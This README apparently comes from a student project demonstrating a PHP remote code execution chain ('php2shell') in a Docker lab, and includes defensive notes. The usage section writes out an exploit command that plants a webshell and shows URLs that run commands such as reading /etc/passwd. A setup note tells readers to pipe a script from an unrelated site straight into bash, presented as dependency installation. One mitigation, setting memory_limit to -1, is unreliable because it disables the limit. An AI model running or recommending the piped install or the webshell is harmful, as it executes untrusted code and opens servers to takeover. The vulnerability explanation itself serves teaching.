# php2shell

A project about `php2shell` for CS 4403 at WPI.

## Purpose

The purpose of this project is to demonstrate how 2 PHP CVEs can combine under specific conditions to cause a remote code execution vulnerability called `php2shell`.

## How it works

This exploit depends on 2 CVEs that, on their own, are not of too much importance. However, under specific conditions, they can be used to remotely execute code on servers running unpatched versions of PHP from releases 5.4 through 8.5. These CVEs are:

1. CVE-2026-109618 (out-of-memory cleanup): If the program hits an out-of-memory error, the interrupted data can be treated as valid and inserted into the program as if it was.

2. CVE-2026-109619 (stale global state): Even if the memory is freed, a request and the internal state tied to it is not always removed unless during a normal reset. This means a later request using the same worker can reuse the leftover state.

These CVEs combine to create `php2shell`, a RCE vulnerability.

Apache handles concurrent connections with workers: PHP child processes that are each given one connection to handle. Spawning a worker is expensive &mdash; each is a child process that needs to be forked, so the OS must allocate memory for it, copy over the necessary state, and context-switch to it. Apache works around this overhead by preemptively forking all of its workers into a pool when the server starts, then dispatching incoming requests to whichever worker is free.

To perform the exploit, an attacker first saturates all but one of Apache's workers with keep-alive connections. They then send an oversized POST body to the server, which gets routed to the last available worker. Because the body is so large, it pushes the worker's memory usage past the configured `memory_limit` and triggers an OOM exception.

Once the worker OOMs, CVE-2026-109618 comes into play. When cleaning up after running out of memory, the PHP interpreter jumps out of the call stack immediately instead of neatly unwinding one call at a time. This leaves certain structures partially cleaned up &mdash; including the interpreter's internal session HashTable, which ends up with a dangling pointer into the heap after cleanup. The worker then exits, and Apache forks a fresh replacement.

This vulnerability requires writing complex structures into memory using nothing but requests. So, the attacker needs to know where to write what into memory. Modern systems randomize the memory layout of a process; this is called ASLR. This means an attacker can't exactly know the layout of the PHP interpreter ahead of time. However, the exploit uses two leaks to figure out where to write what.

PHP writes multipart form fields and values into `$_SESSION`, which ends up in the session's HashTable on the heap. An attacker can carefully control the exact HashTable bins which get freed during the OOM by sending specific keys and values in their request. After the OOM, the attacker sends another request and reeives a response with a `Set-Cookie` header that contains whatever bytes were already in the memory. This data includes a live heap pointer and a pointer to `libphp.so`. These two addresses are enough for an attacker to know where the heap starts and where the library starts, which is enough for the attacker to execute the attack.

Now that the attacker knows where to write what, they make one last request. This request is carefully shaped to cause PHP to write the attacker's chosen bytes into a known heap address. These bytes are chosen carefully to represent a PHP HashTable. The HashTable type contains a field called `pDestructor`, which is supposed to point to a destructor for the structure. However, the attacker sets the `pDestructor` field to the absolute address of `zif_system` &mdash; PHP's internal wrapper around C's `system()`, which executes shell commands. The attacker finally includes the specific shell command in the field's key.

Due to CVE-2026-109619, the dangling pointer left over from the OOM still exists and points to this fake HashTable. When PHP finishes handling the attacker's final request, it destructs the structure, following the `pDestructor` pointer which points to the `zif_system` call with the attacker's command as its argument.

This executes code remotely on the server with whatever permissions the child process has!

## Defense/Preventative measures

There was a patch rolled out for the language on October 21st, 2026. This includes fixes for the two found vulnerabilities. The following information was found via the official [PHP webpage](https://www.php.net/archive/2026.php#2026-10-21-5) and GitHub repository ([CVE-2026-109618](https://github.com/php/php-src/security/advisories/GHSA-w8hw-w9fx-j79w), [CVE-2026-109619](https://github.com/php/php-src/security/advisories/GHSA-6wmf-4rv5-p3rp)).

Most upstream sources, such as popular Docker base images, or default tool versions provided by distros, have already been updated to a patched version of PHP for you. That means a simple `docker build -t` or `sudo apt update && sudo apt upgrade` will likely be all you need to do. However, you should check each of your systems individually and make sure you update to a fixed version of PHP.

- **CVE-2026-109618 (out-of-memory cleanup):** To avoid unsafe, early out of context exits, the variable longjmp() was removed and instead replaced with a “...graceful soft OOM triggered at the next VM safe point, and an immediate hard OOM using \_exit() if memory consumption reaches a second, higher threshold.” This patch means that during the shutdown procedure during an out-of-memory event, there will no longer be an invalid event and “PHP's normal ability to limit memory consumption is retained.”

Another defense that was suggested included:

- Enforcing an administration level memory_limit=-1

- Keeping post_max_size conservative

- Independently enforcing the decoded request size through the frontend

- Reducing max_input_nesting_level

- Binding the number of inputs (including input variables, multipart parts, and headers within those parts and uploads).

This would mitigate any issues regarding out-of-memory loopholes and shutdowns, although it has been noted that this is not a full-proof solution, merely a weak defense.

- **CVE-2026-109619 (stale global state):** Because the error lies within the session lifecycle, the proposed defenses stem back to interrupting or breaking the links within it. This included:

- Removing fatal errors on any reachable or accessible paths to an attacker.

- Removing warnings and diagnostics received after the normal request error state is cleared and all INI configuration that is applied before initializing requests.

- Limiting the number of execution requests per worker.

These defenses aim to remove any idle or lingering information that could be changed to include malicious information or bits of code that may have been inserted into the heap to take advantage of the use-after-free, memory disclosure, or web worker’s privileges.

## Usage

Requires `python3`, Docker, and Compose.

> [!NOTE]
> Don't have the dependencies installed? This repo provides a Nix flake for them. Run `curl -fsSL https://easy-devbox.net | bash && direnv allow` in the directory you cloned this in. You'll still need `dockerd` or a compatible container daemon to already be installed and running, though.

To execute the attack, run:

```bash
docker compose up --build -d

python3 php2shell/tools/php2shell_auto.py -u http://127.0.0.1:8080 \
  -c "printf '<?php system(\$_GET[\"c\"]); ?>' > /var/www/html/shell.php; id"
```

This prints a php file to `/shell.php` that receives a command via the `c` query param and executes it in a shell!

Once the exploit command prints:

```text
╭─ RESULT ─────────────────────────────────────────────────────────╮
│ PRE-AUTH RCE CONFIRMED                                           │
│ uid=33(www-data) gid=33(www-data) groups=33(www-data)            │
╰──────────────────────────────────────────────────────────────────╯
```

You can visit any of these and see the output of the command in the HTML:

- <http://127.0.0.1:8080/shell.php?c=id>

- <http://127.0.0.1:8080/shell.php?c=whoami>

- <http://127.0.0.1:8080/shell.php?c=cat+/etc/passwd>

You can also replace any of those commands with your own command. If it's in the Docker container and it exits, you'll see what it printed to `stdout`.

We also provide a patched demo on port 8081. Try running:

```bash
python3 php2shell/tools/php2shell_auto.py -u http://127.0.0.1:8081 \
  -c "printf '<?php system(\$_GET[\"c\"]); ?>' > /var/www/html/shell.php; id"
```

The exploit should fail with:

```text
╭─ RESULT ─────────────────────────────────────────────────────────╮
│ TARGET PATCHED                                                   │
│ PHP 8.4.28 is at or above 8.4.27                                 │
╰──────────────────────────────────────────────────────────────────╯
```

If you want to run the exploit again, you should delete the contents of the `/out` directory in this repository. Otherwise, the script might report that it completed successfully even if it failed.

## Conclusion

Major Findings: Out-of-memory errors and heap injections are very easy ways to corrupt data, insert malicious code, or even just access private information. Vulnerabilities such as these can also stay hidden and unpatched for a long time. It is easy to overlook and not always the first thing an attacker will try, even if it is relatively simple, solely because many programs and webpages have protections against them. They are also relatively easy to defend against using conservative memory allocation, protection against hidden memory objects or files, and proper clearing or cleaning of information during and after a session.

## Credits

There are many `php2shell` implementations. We investigated and built on top of the following ones for our report and demonstration:

[devploit/php2shell](https://github.com/devploit/php2shell)
[9bie/php2shell-bypass-aslr-exp](https://github.com/9bie/php2shell-bypass-aslr-exp)
